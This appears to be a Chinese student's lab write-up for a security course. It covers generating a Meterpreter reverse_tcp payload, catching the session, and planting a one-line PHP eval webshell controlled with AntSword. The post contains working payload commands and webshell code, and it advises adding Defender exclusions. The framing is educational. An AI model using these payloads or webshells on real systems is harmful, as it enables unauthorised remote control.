---
layout: post
title: 网络安全作业：Meterpreter 远程控制与一句话木马
date: 2026-12-04 12:00:00 +0800
categories: 网络安全 渗透测试
---

> 说明：本文在本地隔离环境完成。Kali 为攻击机，Windows 虚拟机为被控端；一句话木马部分在本机 phpStudy 上验证。文中 IP 以实际 `ifconfig` / `ipconfig` 为准。

## 一、实验目的

1. 会用 `msfvenom` 生成反向木马，用 `multi/handler` 接收会话。
2. 会看 Meterpreter 的 `sysinfo`、`getuid`，理解反向连接。
3. 会写一句话木马，并用蚁剑连接。
4. 会看微步云沙箱的检测结果。

## 二、实验环境

- 攻击机：Kali Linux，IP `<Kali_IP>`
- 被控端：本机 Windows 11，IP `<Windows_IP>`（与 Kali 的 VMnet 网段互通；本次为了速度用物理机）
- 一句话木马：本机 phpStudy 的 PHP 7.3 内置服务器，`127.0.0.1:8080`
- 工具：msfvenom、msfconsole、蚁剑、微步云沙箱

## 三、关键步骤

### 1. 生成被控端

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<Kali_IP> LPORT=4444 -f exe -o payload.exe
```

`LHOST` 填 Kali 与靶机同网段的 IP，`LPORT` 填一个没被占用的端口。

![msfvenom 生成 payload](/images/meterpreter-01.png)

### 2. 启动监听

```bash
msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST <Kali_IP>; set LPORT 4444; exploit"
```

看到 `Started reverse TCP handler on ...` 就说明在等连接。

### 3. 靶机运行，拿会话

Kali 另开一个终端，在 `payload.exe` 所在目录起 HTTP 服务：

```bash
python3 -m http.server 8000
```

本机浏览器访问：

```text
http://<Kali_IP>:8000/payload.exe
```

下载并运行。Kali 出现：

```text
Meterpreter session 1 opened
```

然后执行：

```text
sysinfo
getuid
```

![session 建立与 sysinfo](/images/meterpreter-02.png)

> 本机实验前给 payload 所在目录加 Defender 排除项（不要整个关闭 Defender）；实验结束后删除目录并移除排除项。

### 4. 提交微步云沙箱

把 `payload.exe` 上传到：

```text
https://s.threatbook.com/
```

截图检测结论即可。

![微步云沙箱检测结果](/images/meterpreter-03.png)

> 只上传自己生成的实验 payload；上传公开沙箱等于公开样本。

### 5. 一句话木马 + 蚁剑

在 `D:\phpstudy_pro\WWW` 下新建 `shell.php`：

```php
<?php @eval($_REQUEST['cmd']); ?>
```

本次 Apache 没有加载 PHP，所以直接用 PHP 7.3 内置服务器起在 8080：

```powershell
D:\phpstudy_pro\Extensions\php\php7.3.4nts\php.exe -S 127.0.0.1:8080 -t D:\phpstudy_pro\WWW
```

这个窗口不要关。浏览器访问：

```text
http://127.0.0.1:8080/shell.php?cmd=system('whoami');
```

能看到当前用户，说明木马可执行代码。

![浏览器执行 whoami](/images/meterpreter-04.png)

打开蚁剑，添加数据：

- URL：`http://127.0.0.1:8080/shell.php`
- 密码：`cmd`
- 编码：UTF8

连接成功后，文件管理里能看到 `D:/phpstudy_pro/WWW` 和 `shell.php`，说明已经控制目标网站。虚拟终端能执行 `whoami` 就顺手执行；如果返回 `ret=-1`，以文件管理截图为准，不用纠结。

![蚁剑连接成功](/images/meterpreter-05.png)

### 6. 实验后清理（本机实验必须做）

- 在 Meterpreter 里执行 `exit` 结束会话。
- 删除 `C:\meterpreter-lab` 整个目录。
- 移除 Defender 的排除项，恢复实时保护。
- 在任务管理器确认没有 `payload.exe` 残留。
- 关闭 PHP 内置服务器的 PowerShell 窗口。
- 删除 `D:\phpstudy_pro\WWW\shell.php`。

## 四、原理（简短）

- `reverse_tcp`：被控端主动连回 Kali，能穿过 NAT，所以比正向连接常用。
- `msfvenom` 生成的 exe 只是 stager，真正的 Meterpreter 是连上后推过去的。
- 一句话木马用 `eval` 执行请求里的 PHP 代码；蚁剑把这套“发命令—收结果”图形化。

## 五、常见问题

1. **会话连不上**：`LHOST` 必须是 Kali 与靶机同网段的 IP，不能填 `127.0.0.1`；`LPORT` 不能被占用。
2. **payload 被 Defender 删除**：实验机里临时关闭实时保护，或把目录加入排除项。
3. **蚁剑连不上**：URL 要指到 `shell.php`，密码必须是 `cmd`；PHP 要能正常解析。

## 六、截图清单

| 编号 | 截图内容 | 文件 |
|---|---|---|
| 1 | `msfvenom` 命令和输出 | `meterpreter-01.png` |
| 2 | `session 1 opened` + `sysinfo` | `meterpreter-02.png` |
| 3 | 微步云沙箱检测结果 | `meterpreter-03.png` |
| 4 | 浏览器执行 `whoami` | `meterpreter-04.png` |
| 5 | 蚁剑连接成功 | `meterpreter-05.png` |

## 七、免责声明

本文所有操作均在本地隔离的虚拟机/本机实验环境中完成，样本为课程实验自行生成，仅用于理解攻击原理与防御思路。请勿将相关技术用于任何未授权目标。
